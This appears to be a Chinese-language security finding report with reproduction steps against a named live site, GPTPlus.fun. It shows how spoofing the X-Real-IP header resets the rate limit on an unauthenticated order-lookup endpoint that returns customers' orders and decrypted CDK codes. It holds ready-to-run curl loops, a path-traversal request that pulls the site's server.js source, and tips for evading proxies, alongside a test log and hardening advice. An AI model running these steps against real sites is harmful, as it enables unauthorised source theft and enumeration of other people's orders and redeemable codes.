# GPTPlus.fun /api/orders/lookup 限流键取客户端可控 X-Real-IP：应用层 5 次/10 分钟配额可逐发重置

## 一句话

`POST /api/orders/lookup` 零鉴权，仅凭 `contact` 即返回该联系方式下的全部订单（`status='fulfilled'` 时附带服务端 `decrypt()` 后的 CDK 明文）。其应用层限流 `isLookupRateLimited()` 的计数键取自 `publicClientIp(req)`，而该函数**优先读取请求头 `x-real-ip`**（server.js L93-94）。每次请求换一个新的 `X-Real-IP` 就得到一个全新空桶，5 次/10 分钟的应用层配额被完全重置。

> 准确口径：绕过的是**应用层**计数。站上另有一层 nginx/出口侧按真实源 IP 的限流叠加，实测出现同键 404/429 交错与单请求超时。因此整体可达速率是「提升到 nginx 层同量级」，**不是无限枚举**。

## 前置条件

- 零 Cookie / 零 Token / 零会话，公网可达即可。
- 仅需一个**格式合法但不存在的** contact（手机号或邮箱；`cleanContact` 只做 trim+lower，`validContact` 仅排除中文），用于区分 404 / 429 两种响应。
- **必须 `curl --noproxy '*'` 直连**（或 python requests `trust_env=False`）：走代理会改写出口 IP/请求头，直接导致假阴性。
- 目标限流为应用层 JSON 429；若拿到的是 nginx/WAF 的 HTML 429，说明只触发了边缘层，本条不成立（或尚未观察到应用层）。

## 复现步骤

### 0) 源码定位（可选，但能直接定性）

```bash
H='https://<host>'
curl -sS --noproxy '*' "$H/assets/uploads/%2e%2e%2f%2e%2e%2fserver.js" -o server.js
grep -n "publicClientIp\|isLookupRateLimited" server.js
# L93-94:
# function publicClientIp(req){return String(req.headers['x-real-ip']||req.socket.remoteAddress||'').trim().replace('::ffff:','')||'unknown'}
# function isLookupRateLimited(req){const stamp=Date.now(),windowMs=10*60*1000,limit=5,key=publicClientIp(req),...}
```

关键点：`key = publicClientIp(req)`，而 `publicClientIp` 第一优先级是 `req.headers['x-real-ip']`——客户端完全可控。

### 1) 造基线：固定同一个 X-Real-IP，连发 6 次

```bash
for i in $(seq 1 6); do
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} ' -X POST "$H/api/orders/lookup" \
    -H 'Content-Type: application/json' \
    -H 'X-Real-IP: RL_A' \
    -d '{"contact":"nonexist_probe_9137"}'
done; echo
# 期望：404 404 404 404 404 429
# 第 6 次 body：{"error":"查询次数过多，已触发限流风控，请联系客服查询。"}   (48B)
# 404 body：   {"error":"未找到该联系方式下的订单"}                          (27B)
```

### 2) 换一个从未使用过的 X-Real-IP（同一时间窗）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' -H 'X-Real-IP: RL_B' \
  -d '{"contact":"nonexist_probe_9137"}'
# 期望：404（第 1 次，计数为 0）
```

### 3) 终局：逐发换全新值，连发 6 次

```bash
for i in $(seq 1 6); do
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} ' -X POST "$H/api/orders/lookup" \
    -H 'Content-Type: application/json' -H "X-Real-IP: RL_D$i" \
    -d '{"contact":"nonexist_probe_9137"}'
done; echo
# 期望：404 404 404 404 404 404 —— 无一 429
```

### 4) 阴性对照（不可省略）

```bash
for i in $(seq 1 6); do
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} ' -X POST "$H/api/orders/lookup" \
    -H 'Content-Type: application/json' \
    -d '{"contact":"nonexist_probe_9137"}'
done; echo
# 期望：404 429 429 429 429 429（真实出口 IP 的桶已被打满）
```

### 5) 可逆性反证

去掉伪造头立即回到 429；换回一个已滑出窗口的旧键也回 404 —— 证明 429 与该头取值一一对应，而不是服务端随机抖动。

## 判据（成立需同时满足）

1. **阈值可复现**：固定同一 `X-Real-IP`，第 1–5 次 404、第 6 次 429；404/429 的 body 字节数可区分（27B vs 48B）。
2. **换键即重置**：同一时间窗换一个从未用过的 `X-Real-IP`，第 1 次立即 404 而非 429。
3. **可无限重置**：逐发换全新值连发 ≥6 次，全部 404、无一 429。
4. **阴性对照成立**：完全不带该头时按真实出口 IP 计数，第 2 次起即 429（说明桶真实存在，429 由应用层计数产生）。
5. **头选择性**：`X-Forwarded-For` 等其他转发头不改变计数，唯一被采信的是 `X-Real-IP`（与源码一致）。

只满足第 3 条、没有第 1/4 条 = 大概率是「接口本来就返回 404」，属误判。

## 影响边界（务必如实转述）

- 该接口本身零鉴权，`contact` 命中即返回该联系方式下全部订单；`status='fulfilled'` 时附带解密后的 CDK 明文。限流是这条「订单 / CDK 明文枚举」链路上**唯一的技术门槛**，绕过它等于把凭据强度验证/枚举的代价大幅压低。
- 但应用层之上仍有 nginx/出口侧按真实源 IP 的限流：实测出现过同键 404/429 交错（如 #2/#6/#7 为 429）、同键连发 7 次全 404、以及带全新头仍 429 且单命令超时 2 分钟的情况。结论必须写成「应用层计数可被 X-Real-IP 重置，整体可达速率提升到 nginx 层同量级」，不要宣称无限枚举或无限速。

## 失败时的常见原因

1. **走了代理**：出口 IP 与请求头被改写 → 全阴性。必须 `--noproxy '*'`。
2. **没造 429 基线**：干净 IP 上固定键前 5 次本来就是 404，会误判「没有限流/没有绕过」。必须成对做第 1、4 步。
3. **复用了已打满的键**：第 1 次就 429，不代表绕过失败，换一个全新值再试。
4. **429 是 nginx HTML 页**：说明只撞到边缘层，看不到应用层分叉；降低速率/换出口后重试，或改用同源直连端口。
5. **contact 不合法**：返回 400「请输入有效的下单联系方式」，看不到 404/429 分叉；用「格式合法 + 不存在」的值。
6. **目标改版**：若 `publicClientIp` 改为只读 socket 地址或校验可信代理链，本条失效；以源码/实测为准，不要照抄结论。
7. **逐发换键仍偶发 429/超时**：正常，边缘层在按真实 IP 计。串行、低并发、接受该层节流。

## 加固建议

- nginx 入口强制覆盖而非透传：`proxy_set_header X-Real-IP $remote_addr;`（同时剥离客户端传入的 `X-Real-IP` / `X-Forwarded-For`）。
- 应用侧限流键改用 socket 地址，或仅在「来源是可信反代」时才采信转发头，并校验代理链。
- 对零鉴权枚举面（订单查询）改为「订单号 + contact」双因子或加验证码/行为风控；`/status` 读接口同样要求归属校验。

## 实测记录（task#209 / finding_id=2068，2026-11-11 15:17–15:22 UTC，全部 --noproxy '*'）

- 固定 `X-Real-IP: ZZQ_RL_A` × 6 → `404 404 404 404 404 429`（第 6 次 429/48B）。
- 换 `X-Real-IP: ZZQ_RL_B` 第 1 发 → `404`（同一时间窗，计数 0）；原键第 7 发 → `404`（窗口滑出）。
- 逐发 `ZZQ_RL_D1..D6` × 6 → `404 404 404 404 404 404`，无一 429。
- 不带该头 × 6 → `404 429 429 429 429 429`。
- server.js（200/80036B，md5 `0b1608479235538963c94f34ab7cd27c`）L93-94 与 `isLookupRateLimited` 源码一致。